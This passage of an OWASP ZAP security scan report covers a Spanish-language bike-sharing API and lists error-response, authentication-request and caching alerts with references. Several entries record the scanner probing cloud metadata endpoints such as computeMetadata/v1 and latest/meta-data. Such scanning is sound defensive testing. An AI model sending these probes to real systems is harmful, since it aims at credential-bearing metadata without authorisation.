  * Other Info: ``
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/
  * Node Name: `http://frontend/api/usuarios/ ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/desbloquear
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/desbloquear`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/desbloquear/
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/desbloquear/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/finalizar
  * Node Name: `http://frontend/api/viajes/finalizar ()({anclajeDestinoId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/viajes/finalizar
  * Node Name: `http://frontend/api/viajes/finalizar ()({anclajeDestinoId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `409`
  * Other Info: ``
* URL: http://frontend/api/viajes/finalizar/
  * Node Name: `http://frontend/api/viajes/finalizar/ ()({anclajeDestinoId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/iniciar
  * Node Name: `http://frontend/api/viajes/iniciar ()({codigoBicicleta})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/viajes/iniciar/
  * Node Name: `http://frontend/api/viajes/iniciar/ ()({codigoBicicleta})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/computeMetadata/v1/
  * Node Name: `http://frontend/computeMetadata/v1/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/latest/meta-data/
  * Node Name: `http://frontend/latest/meta-data/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/metadata/instance
  * Node Name: `http://frontend/metadata/instance ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/metadata/v1
  * Node Name: `http://frontend/metadata/v1 ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/opc/v1/instance/
  * Node Name: `http://frontend/opc/v1/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/opc/v2/instance/
  * Node Name: `http://frontend/opc/v2/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/openstack/latest/meta_data.json
  * Node Name: `http://frontend/openstack/latest/meta_data.json ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10
  * Node Name: `http://frontend/api/admin/cupones/10 ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10
  * Node Name: `http://frontend/api/admin/cupones/10 ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/
  * Node Name: `http://frontend/api/admin/cupones/10/ ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10 ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10 ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/ ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10
  * Node Name: `http://frontend/api/bicicletas/10 ()({codigo})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10
  * Node Name: `http://frontend/api/bicicletas/10 ()({codigo})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/ ()({codigo})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10 ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10 ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/ ()({nombre,direccion,capacidad})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10 ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10 ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/ ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10 ()({nombre,apellido,dni,telefono,rol})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10 ()({nombre,apellido,dni,telefono,rol})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/ ()({nombre,apellido,dni,telefono,rol})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``


Instances: 629

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Authentication Request Identified ](https://www.zaproxy.org/docs/alerts/10111/)



##### Informational (Low)

### Description

The given request has been identified as an authentication request. The 'Other Info' field contains a set of key=value lines which identify any relevant fields. If the request is in a context which has an Authentication Method set to "Auto-Detect" then this rule will change the authentication to match the request identified.

* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: ``
  * Evidence: `password`
  * Other Info: `userParam=email
userValue=zaproxy@example.com
passwordParam=password`
* URL: http://frontend/api/auth/login
  * Node Name: `http://frontend/api/auth/login ()({email,password})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: ``
  * Evidence: `password`
  * Other Info: `userParam=email
userValue=zaproxy@example.com
passwordParam=password`


Instances: 2

### Solution

This is an informational alert rather than a vulnerability and so there is nothing to fix.

### Reference


* [ https://www.zaproxy.org/docs/desktop/addons/authentication-helper/auth-req-id/ ](https://www.zaproxy.org/docs/desktop/addons/authentication-helper/auth-req-id/)



#### Source ID: 3

### [ Non-Storable Content ](https://www.zaproxy.org/docs/alerts/10049/)



##### Informational (Medium)

### Description

The response contents are not storable by caching components such as proxy servers. If the response does not contain sensitive, personal or user-specific information, it may benefit from being stored and cached, to improve performance.

* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `DELETE `
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `no-store`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10 ()({nombre,tipo,tiempoPermitidoMinutos,precio,tarifaMinutoExtra,viajesPorDia,tiempoEsperaMinutos,descripcion,promocional,promoHasta})`
  * Method: `PUT`
  * Parameter: ``
  * Attack: ``
  * Evidence: `PUT `
  * Other Info: ``

Instances: Systemic


### Solution

The content may be marked as storable by ensuring that the following conditions are satisfied:
The request method must be understood by the cache and defined as being cacheable ("GET", "HEAD", and "POST" are currently defined as cacheable)
The response status code must be understood by the cache (one of the 1XX, 2XX, 3XX, 4XX, or 5XX response classes are generally understood)
The "no-store" cache directive must not appear in the request or response header fields
For caching by "shared" caches such as "proxy" caches, the "private" response directive must not appear in the response
For caching by "shared" caches such as "proxy" caches, the "Authorization" header field must not appear in the request, unless the response explicitly allows it (using one of the "must-revalidate", "public", or "s-maxage" Cache-Control response directives)
In addition to the conditions above, at least one of the following conditions must also be satisfied by the response:
It must contain an "Expires" header field
It must contain a "max-age" response directive
For "shared" caches such as "proxy" caches, it must contain a "s-maxage" response directive
It must contain a "Cache Control Extension" that allows it to be cached
It must have a status code that is defined as cacheable by default (200, 203, 204, 206, 300, 301, 404, 405, 410, 414, 501).

### Reference


* [ https://datatracker.ietf.org/doc/html/rfc7234 ](https://datatracker.ietf.org/doc/html/rfc7234)
* [ https://datatracker.ietf.org/doc/html/rfc7231 ](https://datatracker.ietf.org/doc/html/rfc7231)
* [ https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html ](https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html)


#### CWE Id: [ 524 ](https://cwe.mitre.org/data/definitions/524.html)


#### WASC Id: 13

#### Source ID: 3


